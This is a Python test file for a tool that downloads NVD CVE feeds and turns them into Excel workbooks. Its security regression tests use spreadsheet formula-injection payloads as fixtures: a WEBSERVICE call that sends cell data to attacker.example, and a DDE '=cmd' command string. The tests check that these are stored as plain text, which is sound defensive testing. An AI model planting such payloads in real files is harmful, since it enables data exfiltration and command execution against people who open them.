def test_truncate_summary_long():
    """Test truncate_summary appends ellipsis only when over limit."""
    result = truncate_summary("x" * 201)
    assert result == "x" * 200 + "..."
    assert len(result) == 203


def test_truncate_summary_custom_max_len():
    """Test truncate_summary respects custom max_len."""
    assert truncate_summary("abcdef", max_len=3) == "abc..."
    assert truncate_summary("abc", max_len=3) == "abc"


# --- Tests for json_to_xlsx.fit_column_widths ---


def test_fit_column_widths_clamped():
    """Test fit_column_widths clamps widths to MIN/MAX bounds."""
    from openpyxl import Workbook

    wb = Workbook()
    ws = wb.active
    fit_column_widths(ws, ["A", "B", "C"], [5, 500, 0])
    # Column A: content 5 < MIN_COL_WIDTH (15) -> clamped to 15
    assert ws.column_dimensions["A"].width == 15
    # Column B: content 500 > MAX_COL_WIDTH (100) -> clamped to 100
    assert ws.column_dimensions["B"].width == 100
    # Column C: content 0 < MIN_COL_WIDTH -> clamped to 15
    assert ws.column_dimensions["C"].width == 15


# --- Tests for json_to_xlsx.collect_feed_files ---


def test_collect_feed_files(tmp_path):
    """Test collect_feed_files returns sorted yearly feeds only."""
    data_dir = tmp_path / "feeds"
    data_dir.mkdir()
    (data_dir / "nvdcve-2.0-2024.json").write_text("{}", encoding="utf-8")
    (data_dir / "nvdcve-2.0-2023.json").write_text("{}", encoding="utf-8")
    (data_dir / "nvdcve-2.0-modified.json").write_text("{}", encoding="utf-8")
    (data_dir / "nvdcve-2.0-recent.json").write_text("{}", encoding="utf-8")
    (data_dir / "other.json").write_text("{}", encoding="utf-8")

    files = collect_feed_files(data_dir)
    assert [f.name for f in files] == [
        "nvdcve-2.0-2023.json",
        "nvdcve-2.0-2024.json",
    ]


def test_collect_feed_files_missing_dir(tmp_path, capsys):
    """Test collect_feed_files handles a missing data directory."""
    result = collect_feed_files(tmp_path / "nope")
    assert result == []
    assert "nope" in capsys.readouterr().out


# --- Tests for utils.feed_year ---


def test_feed_year_matches_and_rejects():
    """Test feed_year extracts the 4-digit year from feed filenames."""
    assert feed_year("nvdcve-2.0-2024.json") == "2024"
    assert feed_year("nvdcve-2.0-2002.json") == "2002"
    assert feed_year("nvdcve-2.0-modified.json") is None
    assert feed_year("nvdcve-2.0-recent.json") is None
    assert feed_year("nvdcve-1.1-2024.json") is None
    assert feed_year("random.json") is None
    assert feed_year("") is None


# --- Tests for utils.extract_english_description ---


def test_extract_english_description_variants():
    """Test extract_english_description handles list/dict/None inputs."""
    assert extract_english_description(None) == ""
    assert extract_english_description([]) == ""
    assert extract_english_description("not-a-list") == ""
    assert extract_english_description([{"lang": "en", "value": "ok"}]) == "ok"
    assert extract_english_description([{"lang": "es", "value": "no"}]) == ""
    assert extract_english_description([{"lang": "en", "value": "a\r\nb"}]) == "a\nb"


# --- Tests for utils.find_best_cvss_metric ---


def test_find_best_cvss_metric_none_metrics():
    """Test find_best_cvss_metric returns None on invalid metrics."""
    assert find_best_cvss_metric(None, ["cvssMetricV31"]) is None
    assert find_best_cvss_metric("not-a-dict", ["cvssMetricV31"]) is None
    assert find_best_cvss_metric({}, ["cvssMetricV31"]) is None


def test_find_best_cvss_metric_priority_order():
    """Test find_best_cvss_metric prefers Primary then version order."""
    metrics = {
        "cvssMetricV31": [{"type": "Secondary", "cvssData": {"baseScore": 5.0}}],
        "cvssMetricV2": [{"type": "Primary", "cvssData": {"baseScore": 4.0}}],
    }
    # Primary beats Secondary regardless of version order.
    key, metric = find_best_cvss_metric(metrics, ["cvssMetricV31", "cvssMetricV2"])
    assert key == "cvssMetricV2"
    assert metric["type"] == "Primary"

    # No Primary anywhere: version order decides (V31 before V2).
    metrics = {
        "cvssMetricV2": [{"type": "Secondary", "cvssData": {"baseScore": 4.0}}],
        "cvssMetricV31": [{"type": "Secondary", "cvssData": {"baseScore": 5.0}}],
    }
    key, _ = find_best_cvss_metric(metrics, ["cvssMetricV31", "cvssMetricV2"])
    assert key == "cvssMetricV31"


def test_find_best_cvss_metric_severity_fallback():
    """Test find_best_cvss_metric falls back to severity-carrying metric."""
    metrics = {"cvssMetricV31": [{"type": "Secondary", "baseSeverity": "HIGH", "cvssData": None}]}
    key, metric = find_best_cvss_metric(metrics, ["cvssMetricV31"])
    assert key == "cvssMetricV31"
    assert metric["baseSeverity"] == "HIGH"


# --- Tests for utils.extract_cvss_data ---


def test_extract_cvss_data_variants():
    """Test extract_cvss_data handles normal, missing, and malformed data."""
    score, severity, vector = extract_cvss_data(
        {"cvssData": {"baseScore": 7.5, "baseSeverity": "HIGH", "vectorString": "V"}}
    )
    assert score == 7.5
    assert severity == "HIGH"
    assert vector == "V"

    # No cvssData at all -> empty everything.
    score, severity, vector = extract_cvss_data({})
    assert score == ""
    assert severity == ""
    assert vector == ""

    # Severity falls back to metric-level fields.
    _, severity, _ = extract_cvss_data({"baseSeverity": "LOW", "cvssData": {}})
    assert severity == "LOW"

    # Non-numeric baseScore is stringified.
    score, _, _ = extract_cvss_data({"cvssData": {"baseScore": "9.8"}})
    assert score == "9.8"


# --- Tests for validate_xlsx.build_json_lookup ---


def test_build_json_lookup(tmp_path):
    """Test build_json_lookup maps CVE IDs to normalized entries."""
    feed = tmp_path / "nvdcve-2.0-2024.json"
    feed.write_text(
        json.dumps(
            {
                "vulnerabilities": [
                    {"cve": {"id": "CVE-2024-1", "descriptions": []}},
                    {"cve": None},
                    {"cve": {"id": "", "descriptions": []}},
                    "not-a-dict",
                ]
            }
        ),
        encoding="utf-8",
    )
    lookup = build_json_lookup(feed)
    assert set(lookup) == {"CVE-2024-1"}
    assert lookup["CVE-2024-1"]["cve_id"] == "CVE-2024-1"


# --- Tests for validate_xlsx.validate_workbook ---


def test_validate_workbook_roundtrip(tmp_path):
    """Test validate_workbook succeeds for a freshly built workbook."""
    data_dir = tmp_path / "feeds"
    data_dir.mkdir()
    (data_dir / "nvdcve-2.0-2024.json").write_text(
        json.dumps(
            {
                "vulnerabilities": [
                    {
                        "cve": {
                            "id": "CVE-2024-1",
                            "descriptions": [{"lang": "en", "value": "d"}],
                        }
                    }
                ]
            }
        ),
        encoding="utf-8",
    )
    out = tmp_path / "wb.xlsx"
    build_workbook(data_dir=data_dir, output_file=out)
    assert validate_workbook(data_dir=data_dir, xlsx_path=out) == 0


def test_validate_workbook_missing_workbook(tmp_path, capsys):
    """Test validate_workbook returns 1 when the workbook is missing."""
    data_dir = tmp_path / "feeds"
    data_dir.mkdir()
    (data_dir / "nvdcve-2.0-2024.json").write_text("{}", encoding="utf-8")
    assert validate_workbook(data_dir=data_dir, xlsx_path=tmp_path / "gone.xlsx") == 1
    assert "not found" in capsys.readouterr().out


def test_validate_workbook_no_feeds(tmp_path, capsys):
    """Test validate_workbook returns 1 when no feeds exist."""
    out = tmp_path / "wb.xlsx"
    build_workbook(data_dir=tmp_path / "empty", output_file=out)
    assert validate_workbook(data_dir=tmp_path / "empty", xlsx_path=out) == 1
    assert "No yearly" in capsys.readouterr().out


def test_validate_workbook_detects_tampering(tmp_path):
    """Test validate_workbook catches rows removed from the workbook."""
    data_dir = tmp_path / "feeds"
    data_dir.mkdir()
    (data_dir / "nvdcve-2.0-2024.json").write_text(
        json.dumps(
            {
                "vulnerabilities": [
                    {
                        "cve": {
                            "id": "CVE-2024-1",
                            "descriptions": [{"lang": "en", "value": "d"}],
                        }
                    },
                    {
                        "cve": {
                            "id": "CVE-2024-2",
                            "descriptions": [{"lang": "en", "value": "e"}],
                        }
                    },
                ]
            }
        ),
        encoding="utf-8",
    )
    out = tmp_path / "wb.xlsx"
    build_workbook(data_dir=data_dir, output_file=out)

    # Remove one row from the sheet, then re-save.
    from openpyxl import load_workbook

    wb = load_workbook(out)
    wb["2024"].delete_rows(2)
    wb.save(out)
    wb.close()

    assert validate_workbook(data_dir=data_dir, xlsx_path=out) == 1


# --- Tests for run_pipeline.run_command ---


def test_run_command_success(tmp_path):
    """Test run_command runs a valid script and returns True."""
    script = tmp_path / "ok_script.py"
    script.write_text("print('hello')\n", encoding="utf-8")
    assert run_command(script, "Test step") is True


def test_run_command_failure(tmp_path):
    """Test run_command returns False for a failing script."""
    script = tmp_path / "bad_script.py"
    script.write_text("import sys; sys.exit(3)\n", encoding="utf-8")
    assert run_command(script, "Failing step") is False


def test_run_command_missing_script(tmp_path):
    """Test run_command returns False when the script does not exist."""
    assert run_command(tmp_path / "nope.py", "Missing step") is False


# --- Security regression tests ---


def test_collect_feed_links_rejects_http_and_off_host():
    """Feed links must be HTTPS on the official NVD host only."""
    html = """
    <a href="http://nvd.nist.gov/feeds/json/cve/2.0/nvdcve-2.0-2024.json.zip">http</a>
    <a href="https://evil.example/nvdcve-2.0-2024.json.zip">off-host</a>
    <a href="//mirror.example/nvdcve-2.0-2023.json.zip">off-host-relative</a>
    <a href="/feeds/json/cve/2.0/nvdcve-2.0-2022.json.zip">valid</a>
    """
    links = collect_feed_links(html)
    assert links == ["https://nvd.nist.gov/feeds/json/cve/2.0/nvdcve-2.0-2022.json.zip"]


class _FakeResponse:
    """Minimal requests response double for download_feed tests."""

    def __init__(self, chunks):
        self._chunks = chunks
        self.headers = {}

    def __enter__(self):
        return self

    def __exit__(self, *args):
        return False

    def raise_for_status(self):
        return None

    def iter_content(self, chunk_size):
        yield from self._chunks


def test_download_feed_success_writes_file(tmp_path, monkeypatch):
    """Test download_feed writes the joined chunks to the target path."""
    monkeypatch.setattr(
        "download_nvd.requests.get",
        lambda *a, **kw: _FakeResponse([b"chunk1", b"chunk2"]),
    )
    target = tmp_path / "feed.json.zip"
    assert download_feed("https://nvd.nist.gov/feed.json.zip", target, {}) is True
    assert target.read_bytes() == b"chunk1chunk2"
    assert not target.with_name(target.name + ".part").exists()


def test_download_feed_enforces_size_cap(tmp_path, monkeypatch, capsys):
    """Test download_feed aborts when the body exceeds the safety cap."""
    monkeypatch.setattr(
        "download_nvd.requests.get",
        lambda *a, **kw: _FakeResponse([b"x" * 8, b"y" * 8]),
    )
    target = tmp_path / "feed.json.zip"
    assert (
        download_feed("https://nvd.nist.gov/feed.json.zip", target, {}, max_download_bytes=10)
        is False
    )
    assert not target.exists()
    assert not target.with_name(target.name + ".part").exists()
    assert "safety cap" in capsys.readouterr().out


def test_append_text_row_stores_formula_like_string_as_text(tmp_path):
    """Strings starting with '=' must be stored as text, never formulas."""
    from openpyxl import Workbook

    from json_to_xlsx import append_text_row

    malicious = '=WEBSERVICE("http://attacker.example/"&A1)'
    wb = Workbook()
    ws = wb.active
    append_text_row(ws, ["CVE-2024-1", malicious])
    out = tmp_path / "injection.xlsx"
    wb.save(out)
    wb.close()

    wb2 = load_workbook(out)
    try:
        cell = wb2.active.cell(row=1, column=2)
        assert cell.value == malicious
        assert cell.data_type == "s"
    finally:
        wb2.close()


def test_build_workbook_never_writes_formulas_from_feed_data(tmp_path):
    """End-to-end: '='-prefixed CVE fields land in the workbook as text."""
    data_dir = tmp_path / "feeds"
    data_dir.mkdir()
    (data_dir / "nvdcve-2.0-2024.json").write_text(
        json.dumps(
            {
                "vulnerabilities": [
                    {
                        "cve": {
                            "id": "CVE-2024-666",
                            "descriptions": [{"lang": "en", "value": '=cmd|"/C calc"!A0 payload'}],
                            "metrics": {
                                "cvssMetricV31": [
                                    {
                                        "type": "Primary",
                                        "cvssData": {
                                            "baseScore": 9.8,
                                            "baseSeverity": "CRITICAL",
                                            "vectorString": "=SUM(A1:A2)",
                                        },
                                    }
                                ]
                            },
                        }
                    }
                ]
            }
        ),
        encoding="utf-8",
    )
    out = tmp_path / "guard.xlsx"
    build_workbook(data_dir=data_dir, output_file=out)

    wb = load_workbook(out)
    try:
        year_ws = wb["2024"]
        desc_cell = year_ws.cell(row=2, column=2)
        vector_cell = year_ws.cell(row=2, column=7)
        assert desc_cell.value == '=cmd|"/C calc"!A0 payload'
        assert desc_cell.data_type == "s"
        assert vector_cell.value == "=SUM(A1:A2)"
        assert vector_cell.data_type == "s"
        for row in year_ws.iter_rows():
            for cell in row:
                assert cell.data_type != "f"
        for row in wb["INDEX"].iter_rows():
            for cell in row:
                assert cell.data_type != "f"
    finally:
        wb.close()
